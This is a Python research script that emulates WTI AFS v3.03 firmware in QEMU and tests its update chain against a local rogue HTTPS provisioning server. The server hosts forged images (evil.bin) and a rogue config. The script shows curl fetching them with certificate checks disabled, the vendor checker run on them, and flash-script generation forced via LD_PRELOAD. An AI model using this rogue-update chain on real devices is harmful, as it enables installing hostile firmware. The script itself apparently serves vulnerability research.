#!/usr/bin/env python3
"""Boot the WTI AFS v3.03 rootfs in the IotAgentQemu harness and drive the vendor update chain.
usage: drive3.py <rootfs> <work_dir> <forge_dir> <out.json>
"""
import sys, json, dataclasses, time, traceback, threading, functools, http.server, ssl
sys.path.insert(0, "/home/tangzhizhuo/IotAgentQemu")
from pathlib import Path
import experiments.mvp_guardrailed_harness.vm_substrate as vs
from experiments.mvp_guardrailed_harness.resource_closure import discover_firmware_profile
from experiments.mvp_guardrailed_harness.run_dcal37_emulation_benchmark import build_adapter_from_profile
from experiments.mvp_guardrailed_harness.contracts import BootProfileSpec, KvOrigin, KvProvenanceEntry
from experiments.mvp_guardrailed_harness.family_live_backend import FamilyLiveRuntime
from experiments.mvp_guardrailed_harness.env_paths import resolve_arm_virt_kernel

rootfs = Path(sys.argv[1]).resolve(); work = Path(sys.argv[2]); forge = Path(sys.argv[3]).resolve()
out_json = Path(sys.argv[4])
PORT = 8443

# The vendor loader (ld-2.16.so, an OpenEmbedded build) has only /usr/local/lib as its built-in
# search path and looks for its cache at /usr/local/etc/ld.so.cache, which the ramdisk image does
# not contain (the image only ships /etc/ld.so.cache).  The kernel hands unknown key=value cmdline
# parameters to init as environment, so pass LD_LIBRARY_PATH=/lib:/usr/lib on the kernel command
# line; otherwise the first exec of /bin/sh already fails with "libdl.so.2: cannot open ...".
_orig_qemu_command = vs.MicroVmSubstrate._qemu_command
def _qemu_command(self):
    cmd = list(_orig_qemu_command(self))
    i = cmd.index("-append")
    cmd[i + 1] = cmd[i + 1] + " LD_LIBRARY_PATH=/lib:/usr/lib"
    return cmd
vs.MicroVmSubstrate._qemu_command = _qemu_command

URL = "https://192.168.0.2:%d" % PORT
CMDS = [
 # --- environment -------------------------------------------------------------------------
 "stty -echo; uname -a",
 "cat /etc/WTI.unit; ls -l /bin/brmd5 /bin/server /bin/curl",
 "mkdir -p /tmp/ramdisk1; chmod 0777 /tmp /tmp/ramdisk1; ls -ld /tmp/ramdisk1",
 "cp /etc/WTI.unit /tmp/WTI.unit; mount --bind /tmp/WTI.unit /etc/WTI.unit; echo WTI.unit-bound-rw",
 # --- 1. vendor checker on an attacker-built image ------------------------------------------
 "cp /ro_verifier/evil.bin /tmp/ramdisk1/name.binary; ls -l /tmp/ramdisk1/name.binary",
 "tail -c 112 /tmp/ramdisk1/name.binary | od -A d -c",
 "/bin/brmd5 /tmp/ramdisk1/name.binary; echo \"brmd5(evil.bin) rc=$?\"",
 "ls -l /tmp/parseOK.txt /tmp/parseFAIL.txt 2>&1",
 "ls -l /tmp/ramdisk1/name.binary; head -c 4 /tmp/ramdisk1/name.binary | od -A n -t x1",
 "cat /tmp/unittypeextract.txt; echo; md5sum /tmp/ramdisk1/name.binary /ro_verifier/payload.uimage",
 "dd if=/tmp/ramdisk1/name.binary bs=1 skip=64 count=47 2>/dev/null; echo",
 "cp /ro_verifier/bad.bin /tmp/ramdisk1/name.binary; /bin/brmd5 /tmp/ramdisk1/name.binary; echo \"brmd5(bad.bin) rc=$?\"",
 "ls -l /tmp/parseOK.txt /tmp/parseFAIL.txt 2>&1",
 "cp /ro_verifier/v303.bin /tmp/ramdisk1/name.binary; /bin/brmd5 /tmp/ramdisk1/name.binary; echo \"brmd5(v303.bin) rc=$?\"",
 "ls -l /tmp/parseOK.txt /tmp/parseFAIL.txt 2>&1",
 # --- 2. ZTP download command as built by DoZTP (server+0x3383cc), against a self-signed HTTPS server
 "/bin/curl %s/evil.bin --output /tmp/ramdisk1/name.binary --verbose --retry 5 --retry-delay 5 --connect-timeout 30 -s -f -k; echo \"curl -k rc=$?\"" % URL,
 "ls -l /tmp/ramdisk1/name.binary; /bin/brmd5 /tmp/ramdisk1/name.binary; echo \"brmd5 rc=$?\"; ls /tmp/parseOK.txt /tmp/parseFAIL.txt",
 "/bin/curl %s/evil.bin --output /tmp/ramdisk1/name.binary -s -f; echo \"curl without -k rc=$?\"" % URL,
 "/bin/curl %s/config.xml --output /tmp/config.xml -s -f -k; echo \"curl -k config rc=$?\"" % URL,
 "mount -t tmpfs tmpfs /flash; cp -arf /tmp/config.xml /flash/wti_config.xml; ls -l /flash/wti_config.xml",
 "head -c 160 /flash/wti_config.xml; echo",
 # --- 3. staging + flash script generation (Writefirmdotsh, server+0x326ee0) -----------------
 "mv -f /tmp/ramdisk1/name.binary /tmp/ramdisk1/image.binary1; ls -l /tmp/ramdisk1/image.binary1",
 "mount -o remount,rw /etc; grep firm /etc/crontab; ls -l /etc/firm.sh",
 "LD_PRELOAD=/ro_verifier/wfd.so /bin/server; echo \"Writefirmdotsh rc=$?\"; ls -l /etc/firm.sh",
 "sed -n '1,40p' /etc/firm.sh",
 "sed -n '40,80p' /etc/firm.sh",
 "tail -n 22 /etc/firm.sh",
]

class RT(FamilyLiveRuntime):
    def _prepare_ro_verifier_files(self, shim_build_dir):
        files = super()._prepare_ro_verifier_files(shim_build_dir)
        for n in ("evil.bin", "bad.bin", "v303.bin", "payload.uimage", "wfd.so"):
            files[n] = (forge / n).read_bytes()
        return files

# local HTTPS server with a self-signed certificate for an unrelated name (rogue provisioning server)
handler = functools.partial(http.server.SimpleHTTPRequestHandler, directory=str(forge))
httpd = http.server.ThreadingHTTPServer(("0.0.0.0", PORT), handler)
ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
ctx.load_cert_chain(str(forge / "rogue.pem"), str(forge / "rogue.key"))
httpd.socket = ctx.wrap_socket(httpd.socket, server_side=True)
threading.Thread(target=httpd.serve_forever, daemon=True).start()

log = {"rootfs": str(rootfs), "work_dir": str(work), "commands": []}
profile = discover_firmware_profile(rootfs, firmware_id="wti_afs")
profile = dataclasses.replace(profile, web_daemon="/bin/lt-httpd", web_daemon_cmd="/bin/lt-httpd")
adapter, kv = build_adapter_from_profile(profile, rootfs)
provenance = {k: KvProvenanceEntry(key=k, value=v, origin=KvOrigin.FACTORY) for k, v in kv.items()}
spec = BootProfileSpec(firmware_id=adapter.family_id, arch=adapter.arch, rootfs_path=str(rootfs),
                       builtin_shim_ids=list(adapter.default_builtin_shims), factory_kv=kv,
                       synth_kv={}, var_overlays={}, init_daemons=[], timeout_s=150.0)
kernel = resolve_arm_virt_kernel()
rt = RT(adapter, rootfs, kernel_path=kernel, work_dir=work, boot_timeout_s=150.0,
        readiness_wait_s=8.0, enable_resource_closure=False)
try:
    info = rt.boot(spec, provenance)
    log["boot"] = info
    try:
        log["qemu_cmd"] = rt.vm._qemu_command()
    except Exception as e:
        log["qemu_cmd"] = "unavailable: %s" % e
    for c in CMDS:
        t0 = time.time()
        try:
            rc, out = rt._run_guest(c, timeout=120.0)
        except Exception as e:
            rc, out = -1, "EXC %s: %s" % (type(e).__name__, e)
        log["commands"].append({"cmd": c, "rc": rc, "out": out, "s": round(time.time() - t0, 1)})
        print("### %s\n[rc=%s]\n%s\n" % (c, rc, out), flush=True)
finally:
    try: rt.close()
    except Exception: traceback.print_exc()
    httpd.shutdown()
    out_json.write_text(json.dumps(log, ensure_ascii=False, indent=1))
